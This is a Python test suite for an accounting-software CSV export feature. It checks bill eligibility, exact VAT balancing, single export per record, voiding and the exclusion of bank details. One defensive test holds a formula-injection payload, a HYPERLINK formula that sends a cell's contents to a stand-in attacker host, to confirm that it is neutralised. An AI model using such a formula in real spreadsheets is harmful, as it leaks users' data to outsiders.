"""Exporting to accounting software, by file. (P5.1)

A file that goes into somebody's ledger has to be right in four ways, and the
tests are organised around them.

**Only books-ready invoices go, and the rest say why.** An invoice waiting for
approval, disagreeing with its purchase order, in dispute or missing a number
must not reach the books - and "not exported" with no explanation is
indistinguishable from a bug.

**Every bill balances.** Lines are forced to sum to the invoice's net total, the
VAT split is exact to the cent, and an itemisation gap becomes a visible
adjustment line rather than a bill that fails the import or books a different
total from the invoice.

**A record is exported at most once.** That is a database constraint, not a
check, so there are tests that go round the application and try to break it
directly, and one that simulates two requests racing.

**Nothing leaks.** No payment details in any file, other organizations' data
never visible, and text from documents defused so a hostile supplier name
cannot become a formula.

The column layouts for QuickBooks, Xero and Zoho are NOT asserted against those
products' real templates - nobody here has seen a current import screen - only
against our own table, which is what the screen tells people to check. The
`generic` layout is ours and is tested exactly.
"""
import csv
import hashlib
import io
from datetime import date, datetime
from decimal import Decimal

import pytest

import accounting_export as engine
from roles import ACCOUNTANT, FINANCE_MANAGER, VIEWER
from tests.conftest import auth_header, join_org, make_org, make_user, org_header

BANK_ACCOUNT = "0123456789"
BANK_NAME = "First Bank of Nowhere"


@pytest.fixture
def owner(app):
    return make_user(app, email="owner@example.com", plan="pro")


@pytest.fixture
def supplier(app, owner):
    return make_supplier(app, owner)


def make_supplier(app, owner, name="Acme Supplies Ltd", **extra):
    from extensions import db
    from models import Supplier
    from suppliers import match_key_for

    fields = {
        "email": "billing@acme.example", "payment_terms": "Net 30",
        "country": "NG", "bank_name": BANK_NAME,
        "bank_account_number": BANK_ACCOUNT, "bank_account_name": name,
    }
    fields.update(extra)
    with app.app_context():
        row = Supplier(
            organization_id=owner["organization_id"], name=name,
            match_key=match_key_for(name), currency="NGN", **fields,
        )
        db.session.add(row)
        db.session.commit()
        return row.id


def make_invoice(app, owner, *, number="INV-001", total="1075.00",
                 subtotal="1000.00", tax="75.00", supplier_id=None,
                 vendor="Acme Supplies Ltd", invoice_date="2026-11-01",
                 due_date="2026-12-01", currency="NGN", lines=None,
                 category=None, approval_state=None, disputed=False,
                 validation_status=None, withheld=None):
    from documents import apply_headline_fields
    from extensions import db
    from invoice_schema import normalize
    from models import Extraction

    items = lines if lines is not None else [
        {"description": "Consultancy", "quantity": 1,
         "unit_price": subtotal, "amount": subtotal}]
    document = normalize({
        "vendor": {"name": vendor}, "invoice_number": number,
        "invoice_date": invoice_date, "due_date": due_date,
        "currency": currency, "line_items": items,
        "subtotal": subtotal, "tax": tax, "total": total, "confidence": {},
    })
    with app.app_context():
        row = Extraction(
            organization_id=owner["organization_id"], user_id=owner["id"],
            doc_type="invoice", file_name=f"{number}.pdf",
            file_type="application/pdf", file_size=100,
            supplier_id=supplier_id, data="{}", status="completed",
        )
        apply_headline_fields(row, document)
        row.category = category
        row.approval_state = approval_state
        if disputed:
            row.disputed_at = datetime.utcnow()
        row.validation_status = validation_status
        if withheld is not None:
            row.withholding_amount = Decimal(withheld)
        db.session.add(row)
        db.session.commit()
        return row.id


def configure(client, headers, **extra):
    body = {"defaultAccount": "6000 Purchases"}
    body.update(extra)
    return client.put("/api/accounting/settings", json=body, headers=headers)


def preview(client, headers, kind="bills"):
    return client.get(f"/api/accounting/preview?kind={kind}", headers=headers).get_json()


def export(client, headers, kind="bills", fmt="generic", **extra):
    body = {"kind": kind, "format": fmt}
    body.update(extra)
    return client.post("/api/accounting/exports", json=body, headers=headers)


def file_of(client, headers, export_id):
    response = client.get(f"/api/accounting/exports/{export_id}/download", headers=headers)
    assert response.status_code == 200
    return response.data.decode("utf-8-sig")


def rows_of(text):
    return list(csv.DictReader(io.StringIO(text)))


def held_reasons(body):
    return {h["id"]: " ".join(h["reasons"]) for h in body["held"]}


def ready(app, client, owner):
    """A configured organization with one clean, exportable invoice."""
    headers = auth_header(app, owner)
    configure(client, headers)
    eid = make_invoice(app, owner, supplier_id=make_supplier(app, owner))
    return headers, eid


# ─── Setup ───────────────────────────────────────────────────────────────────
def test_bills_cannot_be_exported_until_an_account_is_chosen(app, client, owner, supplier):
    """Every bill line needs an expense account, the names differ for every
    business, and a file whose accounts do not exist in the target system is
    one the import rejects wholesale. No default is invented."""
    headers = auth_header(app, owner)
    make_invoice(app, owner, supplier_id=supplier)

    body = preview(client, headers)
    assert body["ready"] is False
    assert "default expense account" in body["setup"][0]

    response = export(client, headers)
    assert response.status_code == 400
    assert response.get_json()["code"] == "SETUP_REQUIRED"


def test_choosing_an_account_makes_the_export_available(app, client, owner, supplier):
    headers = auth_header(app, owner)
    make_invoice(app, owner, supplier_id=supplier)
    configure(client, headers, defaultAccount="6000 Purchases")
    assert preview(client, headers)["ready"] is True


def test_a_category_can_book_to_its_own_account(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers, accounts=[
        {"category": "Telecoms", "account": "6210 Communications"}])
    make_invoice(app, owner, number="T-1", supplier_id=supplier, category="Telecoms")
    make_invoice(app, owner, number="G-1", supplier_id=supplier, category="Stationery")

    rows = rows_of(file_of(client, headers,
                           export(client, headers).get_json()["export"]["id"]))
    accounts = {r["Bill No"]: r["Account"] for r in rows}
    assert accounts["T-1"] == "6210 Communications"
    # No mapping for this one, so the default.
    assert accounts["G-1"] == "6000 Purchases"


def test_category_matching_ignores_case_and_spacing(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers, accounts=[
        {"category": "  Office  Supplies ", "account": "6100 Office"}])
    make_invoice(app, owner, supplier_id=supplier, category="office supplies")
    rows = rows_of(file_of(client, headers,
                           export(client, headers).get_json()["export"]["id"]))
    assert rows[0]["Account"] == "6100 Office"


def test_the_same_category_listed_twice_is_refused(app, client, owner):
    """Two mappings that quietly disagree is worse than none."""
    headers = auth_header(app, owner)
    response = configure(client, headers, accounts=[
        {"category": "Telecoms", "account": "A"},
        {"category": "telecoms ", "account": "B"}])
    assert response.status_code == 400
    assert "listed twice" in response.get_json()["fields"]["accounts"]


def test_the_mapping_is_replaced_as_a_set(app, client, owner):
    headers = auth_header(app, owner)
    configure(client, headers, accounts=[{"category": "A", "account": "1"},
                                         {"category": "B", "account": "2"}])
    body = configure(client, headers, accounts=[{"category": "C", "account": "3"}]).get_json()
    assert [a["category"] for a in body["accounts"]] == ["C"]


def test_an_accountant_can_read_the_settings_but_not_change_them(app, client, owner):
    """Where every future bill lands is organization-wide configuration."""
    org = make_org(app, owner, plan="pro")
    clerk = make_user(app, email="clerk@example.com")
    join_org(app, org, clerk, ACCOUNTANT)
    headers = org_header(app, clerk, org)

    assert client.get("/api/accounting/settings", headers=headers).status_code == 200
    assert configure(client, headers).status_code == 403


def test_only_our_own_layout_claims_to_be_verified(app, client, owner):
    """The QuickBooks, Xero and Zoho headings are our best understanding and
    have not been checked against a current import screen. The payload says so
    rather than leaving the screen to imply otherwise."""
    body = client.get("/api/accounting/settings", headers=auth_header(app, owner)).get_json()
    verified = {f["key"]: f["verified"] for f in body["formats"]}
    assert verified == {"generic": True, "quickbooks": False, "xero": False, "zoho": False}
    for f in body["formats"]:
        if not f["verified"]:
            assert "have not been checked" in f["note"]


# ─── Which invoices may go, and why the rest may not ─────────────────────────
def test_a_clean_invoice_is_exportable_and_totalled_per_currency(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, number="N-1", supplier_id=supplier, total="1075.00")
    make_invoice(app, owner, number="U-1", supplier_id=supplier, currency="USD",
                 total="107.50", subtotal="100.00", tax="7.50")

    body = preview(client, headers)
    assert body["count"] == 2
    assert body["totals"] == {"NGN": "1075.00", "USD": "107.50"}
    assert body["heldCount"] == 0


@pytest.mark.parametrize("kwargs, expected", [
    ({"number": ""}, "no invoice number"),
    ({"invoice_date": "last Tuesday"}, "date is missing or can't be read"),
    ({"total": "0.00", "subtotal": "0.00", "tax": "0.00"}, "total is missing"),
    ({"currency": ""}, "no currency"),
    ({"tax": "2000.00"}, "VAT figure doesn't fit"),
])
def test_an_incomplete_invoice_is_held_with_the_reason(
    app, client, owner, supplier, kwargs, expected
):
    headers = auth_header(app, owner)
    configure(client, headers)
    eid = make_invoice(app, owner, supplier_id=supplier, **kwargs)
    body = preview(client, headers)
    assert body["count"] == 0
    assert expected in held_reasons(body)[eid]


def test_a_disputed_invoice_is_held(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    eid = make_invoice(app, owner, supplier_id=supplier, disputed=True)
    body = preview(client, headers)
    assert "in dispute" in held_reasons(body)[eid]
    assert body["held"][0]["code"] == "disputed"


def test_an_invoice_that_failed_validation_is_held(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    eid = make_invoice(app, owner, supplier_id=supplier, validation_status="invalid")
    assert "failed validation" in held_reasons(preview(client, headers))[eid]


def _blocked_match(app, owner, supplier_id, eid, *, overridden=False):
    from extensions import db
    from models import InvoiceMatch, PurchaseOrder

    with app.app_context():
        po = PurchaseOrder(
            organization_id=owner["organization_id"], created_by_user_id=owner["id"],
            supplier_id=supplier_id, po_number=f"PO-{eid[:5]}", currency="NGN",
            status="approved")
        db.session.add(po)
        db.session.flush()
        match = InvoiceMatch(
            organization_id=owner["organization_id"], extraction_id=eid,
            purchase_order_id=po.id, status=InvoiceMatch.CONFIRMED,
            outcome=InvoiceMatch.DISCREPANCY, blocking_count=2)
        if overridden:
            match.overridden_at = datetime.utcnow()
            match.override_note = "Agreed in writing."
        db.session.add(match)
        db.session.commit()


def test_an_invoice_disagreeing_with_its_order_is_held(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    eid = make_invoice(app, owner, supplier_id=supplier)
    _blocked_match(app, owner, supplier, eid)
    body = preview(client, headers)
    assert "disagrees with its purchase order" in held_reasons(body)[eid]
    assert body["held"][0]["code"] == "mismatch"


def test_an_accepted_discrepancy_does_not_hold_the_invoice(app, client, owner, supplier):
    """Somebody with authority accepted it in writing, which is the system
    working."""
    headers = auth_header(app, owner)
    configure(client, headers)
    eid = make_invoice(app, owner, supplier_id=supplier)
    _blocked_match(app, owner, supplier, eid, overridden=True)
    assert preview(client, headers)["count"] == 1


def _approval_rule(app, owner):
    from extensions import db
    from models import ApprovalRule

    with app.app_context():
        db.session.add(ApprovalRule(
            organization_id=owner["organization_id"], name="Everything",
            subject_type=ApprovalRule.INVOICE, active=True))
        db.session.commit()


def test_an_invoice_that_needs_approval_is_held_until_it_has_it(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    _approval_rule(app, owner)
    pending = make_invoice(app, owner, number="P", supplier_id=supplier)
    rejected = make_invoice(app, owner, number="R", supplier_id=supplier,
                            approval_state="rejected")
    approved = make_invoice(app, owner, number="A", supplier_id=supplier,
                            approval_state="approved")

    body = preview(client, headers)
    reasons = held_reasons(body)
    assert "needs approval" in reasons[pending]
    assert "rejected" in reasons[rejected]
    assert approved not in reasons
    assert body["count"] == 1


def test_an_invoice_no_rule_covers_needs_no_approval(app, client, owner, supplier):
    """Most spend needs nobody's signature, and holding every unsubmitted
    invoice would make the export useless."""
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, supplier_id=supplier)
    assert preview(client, headers)["count"] == 1


def test_the_same_bill_number_from_the_same_vendor_is_held(app, client, owner, supplier):
    """Accounting systems reject a duplicate bill number per vendor, and the
    second one is the suspicious one."""
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, number="DUP", supplier_id=supplier)
    second = make_invoice(app, owner, number="DUP", supplier_id=supplier)

    body = preview(client, headers)
    assert body["count"] == 1
    assert "Another bill numbered DUP" in held_reasons(body)[second]


def test_two_vendors_may_both_use_the_same_bill_number(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    other = make_supplier(app, owner, name="Other Vendor Ltd")
    make_invoice(app, owner, number="INV-1", supplier_id=supplier)
    make_invoice(app, owner, number="INV-1", supplier_id=other, vendor="Other Vendor Ltd")
    assert preview(client, headers)["count"] == 2


def test_receipts_and_statements_are_never_exported_as_bills(app, client, owner, supplier):
    from extensions import db
    from models import Extraction

    headers = auth_header(app, owner)
    configure(client, headers)
    with app.app_context():
        for doc_type in ("receipt", "statement"):
            db.session.add(Extraction(
                organization_id=owner["organization_id"], user_id=owner["id"],
                doc_type=doc_type, file_name="x.pdf", file_type="application/pdf",
                file_size=1, data="{}", status="completed", total=Decimal("10")))
        db.session.commit()
    assert preview(client, headers)["scanned"] == 0


# ─── The bills themselves ────────────────────────────────────────────────────
def _bill_rows(app, client, owner, **invoice):
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, supplier_id=make_supplier(app, owner), **invoice)
    result = export(client, headers)
    assert result.status_code == 201, result.get_json()
    return rows_of(file_of(client, headers, result.get_json()["export"]["id"]))


def test_the_lines_add_up_to_the_net_total_and_the_vat_to_the_vat(app, client, owner):
    rows = _bill_rows(app, client, owner, total="1075.00", subtotal="1000.00",
                      tax="75.00")
    assert sum(Decimal(r["Line Net"]) for r in rows) == Decimal("1000.00")
    assert sum(Decimal(r["Line VAT"]) for r in rows) == Decimal("75.00")
    assert Decimal(rows[0]["Bill Total"]) == Decimal("1075.00")


def test_vat_is_split_across_lines_exactly_to_the_cent(app, client, owner):
    """Rounding each share independently and hoping is how a bill ends up one
    cent out and fails an import."""
    lines = [
        {"description": "A", "quantity": 1, "unit_price": "333.33", "amount": "333.33"},
        {"description": "B", "quantity": 1, "unit_price": "333.33", "amount": "333.33"},
        {"description": "C", "quantity": 1, "unit_price": "333.34", "amount": "333.34"},
    ]
    rows = _bill_rows(app, client, owner, lines=lines, subtotal="1000.00",
                      tax="100.01", total="1100.01")
    assert sum(Decimal(r["Line VAT"]) for r in rows) == Decimal("100.01")
    assert sum(Decimal(r["Line Net"]) + Decimal(r["Line VAT"]) for r in rows) == Decimal("1100.01")


def test_an_itemisation_gap_becomes_a_visible_adjustment_line(app, client, owner):
    """The invoice's lines total 900 but its net is 1000 (a shipping charge
    nobody itemised). The bill must equal the invoice, so the gap is a line."""
    lines = [{"description": "Goods", "quantity": 1, "unit_price": "900.00", "amount": "900.00"}]
    rows = _bill_rows(app, client, owner, lines=lines, subtotal="1000.00",
                      tax="75.00", total="1075.00")

    assert sum(Decimal(r["Line Net"]) for r in rows) == Decimal("1000.00")
    adjustment = [r for r in rows if r["Adjustment Line"] == "yes"]
    assert len(adjustment) == 1
    assert Decimal(adjustment[0]["Line Net"]) == Decimal("100.00")
    assert "Adjustment" in adjustment[0]["Description"]


def test_lines_that_already_add_up_get_no_adjustment(app, client, owner):
    rows = _bill_rows(app, client, owner)
    assert not any(r["Adjustment Line"] == "yes" for r in rows)


def test_tax_inclusive_lines_are_corrected_to_the_net_not_booked_twice(app, client, owner):
    """If the line column already includes VAT, summing it and adding VAT again
    would book the tax twice. The adjustment brings the lines back to net."""
    lines = [{"description": "Goods", "quantity": 1, "unit_price": "1075.00", "amount": "1075.00"}]
    rows = _bill_rows(app, client, owner, lines=lines, subtotal="1000.00",
                      tax="75.00", total="1075.00")
    assert sum(Decimal(r["Line Net"]) for r in rows) == Decimal("1000.00")
    assert sum(Decimal(r["Line Net"]) + Decimal(r["Line VAT"]) for r in rows) == Decimal("1075.00")


def test_an_invoice_with_no_line_items_still_makes_a_balanced_bill(app, client, owner):
    rows = _bill_rows(app, client, owner, lines=[])
    assert len(rows) == 1
    assert Decimal(rows[0]["Line Net"]) == Decimal("1000.00")


def test_a_missing_due_date_falls_back_to_the_invoice_date_and_says_so(app, client, owner):
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, supplier_id=make_supplier(app, owner), due_date=None,
                 invoice_date="2026-11-01")
    body = preview(client, headers)
    assert any("Due date isn't stated" in n for n in body["records"][0]["notes"])
    rows = rows_of(file_of(client, headers, export(client, headers).get_json()["export"]["id"]))
    assert rows[0]["Due Date"] == "2026-11-01"


def test_tax_withheld_at_source_is_noted_on_the_bill(app, client, owner):
    rows = _bill_rows(app, client, owner, withheld="50.00")
    assert rows[0]["Tax Withheld At Source"] == "50.00"
    assert "withheld at source" in rows[0]["Memo"]


def test_a_quantity_that_disagrees_with_the_line_amount_is_not_trusted(app, client, owner):
    """Keep the document's quantity and price only when they agree with its
    line amount; otherwise one unit at the line amount, which is consistent."""
    consistent = [{"description": "Widget", "quantity": 2, "unit_price": "500.00", "amount": "1000.00"}]
    rows = _bill_rows(app, client, owner, lines=consistent)
    assert (rows[0]["Quantity"], rows[0]["Unit Amount"]) == ("2", "500.00")


def test_an_inconsistent_quantity_becomes_one_unit_at_the_line_amount(app, client, owner):
    inconsistent = [{"description": "Widget", "quantity": 3, "unit_price": "500.00", "amount": "1000.00"}]
    rows = _bill_rows(app, client, owner, lines=inconsistent)
    assert (rows[0]["Quantity"], rows[0]["Unit Amount"]) == ("1", "1000.00")


def test_the_vendor_is_the_canonical_supplier_name_not_the_scanned_one(app, client, owner):
    """The accounting system knows the vendor by the name on the supplier
    record, not by however this particular scan spelled it."""
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, supplier_id=make_supplier(app, owner, name="Acme Supplies Ltd"),
                 vendor="ACME SUPPLIES LIMITED (scan)")
    rows = rows_of(file_of(client, headers, export(client, headers).get_json()["export"]["id"]))
    assert rows[0]["Vendor"] == "Acme Supplies Ltd"


# ─── Files and formats ───────────────────────────────────────────────────────
def test_the_generic_file_has_exactly_the_documented_columns(app, client, owner):
    headers, _ = ready(app, client, owner)
    text = file_of(client, headers, export(client, headers).get_json()["export"]["id"])
    assert next(csv.reader(io.StringIO(text))) == engine.GENERIC_BILL


@pytest.mark.parametrize("fmt, headings", [
    ("quickbooks", engine.QUICKBOOKS_BILL),
    ("xero", engine.XERO_BILL),
    ("zoho", engine.ZOHO_BILL),
])
def test_each_layout_writes_its_own_headings_and_one_row_per_line(app, client, owner, fmt, headings):
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, supplier_id=make_supplier(app, owner),
                 lines=[{"description": "A", "quantity": 1, "unit_price": "400.00", "amount": "400.00"},
                        {"description": "B", "quantity": 1, "unit_price": "600.00", "amount": "600.00"}])
    text = file_of(client, headers, export(client, headers, fmt=fmt).get_json()["export"]["id"])
    parsed = list(csv.reader(io.StringIO(text)))
    assert parsed[0] == headings
    assert len(parsed) == 3
    assert all(len(row) == len(headings) for row in parsed)


def test_only_the_generic_layout_carries_a_byte_order_mark(app, client, owner):
    """Excel needs it to show accents; an import tool may choke on it."""
    headers = auth_header(app, owner)
    configure(client, headers)
    make_invoice(app, owner, number="A", supplier_id=make_supplier(app, owner))
    make_invoice(app, owner, number="B", supplier_id=make_supplier(app, owner, name="Other Ltd"),
                 vendor="Other Ltd")

    generic = export(client, headers, fmt="generic", ids=[
        client.get("/api/accounting/preview", headers=headers).get_json()["records"][0]["id"]]
    ).get_json()["export"]["id"]
    assert client.get(f"/api/accounting/exports/{generic}/download",
                      headers=headers).data.startswith(b"\xef\xbb\xbf")

    xero = export(client, headers, fmt="xero").get_json()["export"]["id"]
    assert not client.get(f"/api/accounting/exports/{xero}/download",
                          headers=headers).data.startswith(b"\xef\xbb\xbf")


@pytest.mark.parametrize("fmt", ["quickbooks", "xero", "zoho"])
@pytest.mark.parametrize("kind", ["payments", "vendors"])
def test_payments_and_vendors_exist_only_in_the_generic_layout(app, client, owner, fmt, kind):
    """We do not claim to know these products' payment or contact templates."""
    headers, _ = ready(app, client, owner)
    response = export(client, headers, kind=kind, fmt=fmt)
    assert response.status_code == 400
    assert response.get_json()["code"] == "UNSUPPORTED_COMBINATION"


def test_an_unknown_format_or_kind_is_refused(app, client, owner):
    headers, _ = ready(app, client, owner)
    assert export(client, headers, fmt="sage").get_json()["code"] == "UNKNOWN_FORMAT"
    assert export(client, headers, kind="ledger").get_json()["code"] == "UNKNOWN_KIND"


def test_hostile_text_from_a_document_is_defused_in_the_file(app, client, owner):
    """The supplier name and descriptions come from documents anybody can
    upload. A vendor named =HYPERLINK(...) must not become a formula."""
    headers = auth_header(app, owner)
    configure(client, headers)
    evil = '=HYPERLINK("http://evil.example/?x="&A1,"click")'
    make_invoice(app, owner, number="EVIL-1", supplier_id=make_supplier(app, owner, name=evil),
                 lines=[{"description": "@SUM(1+1)", "quantity": 1,
                         "unit_price": "1000.00", "amount": "1000.00"}])
    text = file_of(client, headers, export(client, headers).get_json()["export"]["id"])
    for row in csv.reader(io.StringIO(text)):
        for cell in row:
            assert not cell.startswith(("=", "@")), cell
    assert "'=HYPERLINK" in text and "'@SUM" in text


def test_ordinary_negative_figures_are_not_corrupted_by_the_defence(app, client, owner):
    """A credit-note style adjustment line is a legitimately negative number."""
    lines = [{"description": "Goods", "quantity": 1, "unit_price": "1075.00", "amount": "1075.00"}]
    rows = _bill_rows(app, client, owner, lines=lines)
    negative = [r["Line Net"] for r in rows if r["Adjustment Line"] == "yes"]
    assert negative and negative[0].startswith("-")
    assert not negative[0].startswith("'")


def test_no_payment_details_appear_in_any_export(app, client, owner, supplier):
    """Supplier bank details are the highest-value data in the product, and a
    CSV on a laptop is the least controlled place for them."""
    headers = auth_header(app, owner)
    configure(client, headers)
    for n, (kind, fmt) in enumerate((("bills", "generic"), ("bills", "quickbooks"),
                                     ("bills", "xero"), ("bills", "zoho"),
                                     ("vendors", "generic"))):
        # A fresh invoice each time: once exported, an invoice is - correctly -
        # not available to be exported again.
        make_invoice(app, owner, number=f"PD-{n}", supplier_id=supplier)
        made = export(client, headers, kind=kind, fmt=fmt)
        assert made.status_code == 201, (kind, fmt, made.get_json())
        text = file_of(client, headers, made.get_json()["export"]["id"]).lower()
        for needle in (BANK_ACCOUNT, BANK_NAME.lower(), "iban", "swift", "sort code",
                       "account number", "bank_"):
            assert needle not in text, (kind, fmt, needle)


def test_the_vendors_file_lists_active_suppliers_with_their_tax_treatment(app, client, owner):
    headers = auth_header(app, owner)
    make_supplier(app, owner, name="Active Ltd", tax_entity_type="company", withholding_exempt=True)
    make_supplier(app, owner, name="Archived Ltd", status="archived")
    rows = rows_of(file_of(client, headers, export(client, headers, kind="vendors")
                           .get_json()["export"]["id"]))
    assert [r["Name"] for r in rows] == ["Active Ltd"]
    assert rows[0]["Entity Type"] == "company"
    assert rows[0]["Exempt From Withholding"] == "yes"


def test_the_payments_register_includes_live_payments_only(app, client, owner, supplier):
    from extensions import db
    from models import SupplierPayment

    headers = auth_header(app, owner)
    eid = make_invoice(app, owner, supplier_id=supplier)
    client.post(f"/api/payments/invoices/{eid}", json={"amount": "500.00", "reference": "FT-1"},
                headers=headers)
    client.post(f"/api/payments/invoices/{eid}", json={"amount": "100.00", "reference": "FT-VOID"},
                headers=headers)
    with app.app_context():
        row = SupplierPayment.query.filter_by(reference="FT-VOID").one()
        row.voided_at = datetime.utcnow()
        db.session.commit()

    rows = rows_of(file_of(client, headers, export(client, headers, kind="payments")
                           .get_json()["export"]["id"]))
    assert [r["Reference"] for r in rows] == ["FT-1"]
    assert rows[0]["Amount Paid"] == "500.00"
    assert rows[0]["Bill No"] == "INV-001"


def test_a_download_is_the_exported_file_byte_for_byte(app, client, owner):
    """Regenerating would produce whatever the data says now, and then "the
    file we sent" would stop being a thing anybody could point at."""
    headers, _ = ready(app, client, owner)
    batch = export(client, headers).get_json()["export"]

    response = client.get(f"/api/accounting/exports/{batch['id']}/download", headers=headers)
    assert response.headers["X-Content-SHA256"] == hashlib.sha256(response.data).hexdigest()
    assert "attachment" in response.headers["Content-Disposition"]
    assert response.headers["Cache-Control"] == "no-store"

    # Change the underlying invoice; the stored file must not change.
    from extensions import db
    from models import Extraction

    with app.app_context():
        for row in Extraction.query.all():
            row.vendor_name = "Changed Later"
            row.total = Decimal("1.00")
        db.session.commit()
    again = client.get(f"/api/accounting/exports/{batch['id']}/download", headers=headers)
    assert again.data == response.data


def test_a_list_of_batches_never_carries_the_file(app, client, owner):
    headers, _ = ready(app, client, owner)
    export(client, headers)
    body = client.get("/api/accounting/exports", headers=headers).get_json()
    assert body["total"] == 1
    assert "content" not in body["exports"][0]


# ─── A record is exported at most once ───────────────────────────────────────
def test_exporting_twice_does_not_put_an_invoice_in_two_files(app, client, owner):
    from models import AccountingExportItem

    headers, _ = ready(app, client, owner)
    assert export(client, headers).status_code == 201

    second = export(client, headers)
    assert second.status_code == 400
    assert second.get_json()["code"] == "NOTHING_TO_EXPORT"
    with app.app_context():
        assert AccountingExportItem.query.count() == 1

    body = preview(client, headers)
    assert body["count"] == 0
    assert body["alreadyExported"] == 1
    assert body["heldCount"] == 0, "already exported is not a problem to show as one"


def test_the_database_itself_refuses_a_second_standing_export_of_a_record(app, client, owner):
    """The guarantee is a constraint, not a check - so go round the application
    and try to break it directly."""
    from sqlalchemy.exc import IntegrityError

    from extensions import db
    from models import AccountingExportItem

    headers, eid = ready(app, client, owner)
    export(client, headers)

    with app.app_context():
        first = AccountingExportItem.query.one()
        db.session.add(AccountingExportItem(
            export_id=first.export_id, organization_id=owner["organization_id"],
            record_type="invoice", record_id=eid, ref="X", status="exported",
            live_key=first.live_key))
        with pytest.raises(IntegrityError):
            db.session.flush()
        db.session.rollback()


def test_many_voided_items_may_share_a_null_live_key(app, client, owner):
    """The unique index must treat NULLs as distinct, or a second void would
    fail. True on SQLite and PostgreSQL; asserted so a change of engine notices."""
    from extensions import db
    from models import AccountingExport, AccountingExportItem

    headers, _ = ready(app, client, owner)
    for _ in range(3):
        batch = export(client, headers)
        assert batch.status_code == 201
        client.post(f"/api/accounting/exports/{batch.get_json()['export']['id']}/void",
                    json={"reason": "retry"}, headers=headers)
    with app.app_context():
        assert AccountingExport.query.count() == 3
        assert AccountingExportItem.query.filter(
            AccountingExportItem.live_key.is_(None)).count() == 3
        db.session.rollback()


def test_two_requests_racing_cannot_both_win(app, client, owner, monkeypatch):
    """Eligibility is computed, then another request exports the same record,
    then ours writes. The stale list must be rejected by the constraint - with
    nothing half-written - rather than producing two files.

    Simulated at the engine level inside one session: two real requests each
    hold their own live objects, which a test that replays a finished request's
    ORM objects cannot reproduce.
    """
    from extensions import db
    from models import AccountingExport, AccountingExportItem

    ready(app, client, owner)
    org = owner["organization_id"]

    with app.app_context():
        stale = engine.evaluate(org, "bills")
        assert len(stale["eligible"]) == 1
        monkeypatch.setattr(engine, "evaluate", lambda organization_id, kind: stale)

        engine.create_export(org, owner["id"], kind="bills", fmt="generic")
        db.session.commit()                                   # request A has won

        with pytest.raises(engine.AccountingError) as caught:
            engine.create_export(org, owner["id"], kind="bills", fmt="generic")
        assert caught.value.code == "ALREADY_EXPORTED"        # request B, stale view
        assert caught.value.status == 409

        assert AccountingExport.query.count() == 1, "the loser left a batch behind"
        assert AccountingExportItem.query.count() == 1


def test_exporting_a_chosen_subset_leaves_the_rest_available(app, client, owner, supplier):
    headers = auth_header(app, owner)
    configure(client, headers)
    keep = make_invoice(app, owner, number="KEEP", supplier_id=supplier)
    other = make_invoice(app, owner, number="OTHER", supplier_id=supplier)

    result = export(client, headers, ids=[keep, "not-a-real-id"]).get_json()
    assert result["export"]["recordCount"] == 1
    assert result["skipped"] == ["not-a-real-id"]
    assert [r["id"] for r in preview(client, headers)["records"]] == [other]


def test_a_file_never_exceeds_the_batch_limit_and_says_how_many_remain(
    app, client, owner, supplier, monkeypatch
):
    monkeypatch.setattr(engine, "MAX_BATCH", 2)
    headers = auth_header(app, owner)
    configure(client, headers)
    for i in range(5):
        make_invoice(app, owner, number=f"B-{i}", supplier_id=supplier)

    body = preview(client, headers)
    assert body["count"] == 2 and body["moreAfterLimit"] == 3
    result = export(client, headers).get_json()
    assert result["export"]["recordCount"] == 2
    assert result["moreAfterLimit"] == 3


# ─── The life of a batch ─────────────────────────────────────────────────────
def test_voiding_hands_the_records_back(app, client, owner):
    headers, eid = ready(app, client, owner)
    batch = export(client, headers).get_json()["export"]
    assert preview(client, headers)["count"] == 0

    voided = client.post(f"/api/accounting/exports/{batch['id']}/void",
                         json={"reason": "The import failed."}, headers=headers)
    assert voided.status_code == 200
    assert voided.get_json()["released"] == 1
    assert voided.get_json()["export"]["status"] == "voided"
    assert [r["id"] for r in preview(client, headers)["records"]] == [eid]
    assert export(client, headers).status_code == 201


def test_voiding_needs_a_reason(app, client, owner):
    """It says the books and this file disagree, which is worth one sentence."""
    headers, _ = ready(app, client, owner)
    batch = export(client, headers).get_json()["export"]
    response = client.post(f"/api/accounting/exports/{batch['id']}/void",
                           json={"reason": "  "}, headers=headers)
    assert response.status_code == 400
    assert response.get_json()["code"] == "REASON_REQUIRED"


def test_a_batch_cannot_be_voided_twice_or_confirmed_after_voiding(app, client, owner):
    headers, _ = ready(app, client, owner)
    batch = export(client, headers).get_json()["export"]["id"]
    client.post(f"/api/accounting/exports/{batch}/void", json={"reason": "x"}, headers=headers)

    again = client.post(f"/api/accounting/exports/{batch}/void", json={"reason": "y"}, headers=headers)
    assert again.get_json()["code"] == "ALREADY_VOIDED"
    confirm = client.post(f"/api/accounting/exports/{batch}/confirm", headers=headers)
    assert confirm.get_json()["code"] == "VOIDED"


def test_voiding_is_a_finance_manager_action_because_it_can_double_post(app, client, owner):
    """If the first file WAS imported, handing its invoices back and exporting
    again creates duplicates in the books. Deletion-grade authority."""
    org = make_org(app, owner, plan="pro")
    clerk = make_user(app, email="clerk@example.com")
    manager = make_user(app, email="manager@example.com")
    join_org(app, org, clerk, ACCOUNTANT)
    join_org(app, org, manager, FINANCE_MANAGER)

    from extensions import db
    from models import Supplier
    from suppliers import match_key_for

    with app.app_context():
        supplier_row = Supplier(organization_id=org["id"], name="Org Vendor",
                                match_key=match_key_for("Org Vendor"))
        db.session.add(supplier_row)
        db.session.commit()
        supplier_id = supplier_row.id
    org_owner = {"id": owner["id"], "organization_id": org["id"]}
    make_invoice(app, org_owner, supplier_id=supplier_id, vendor="Org Vendor")

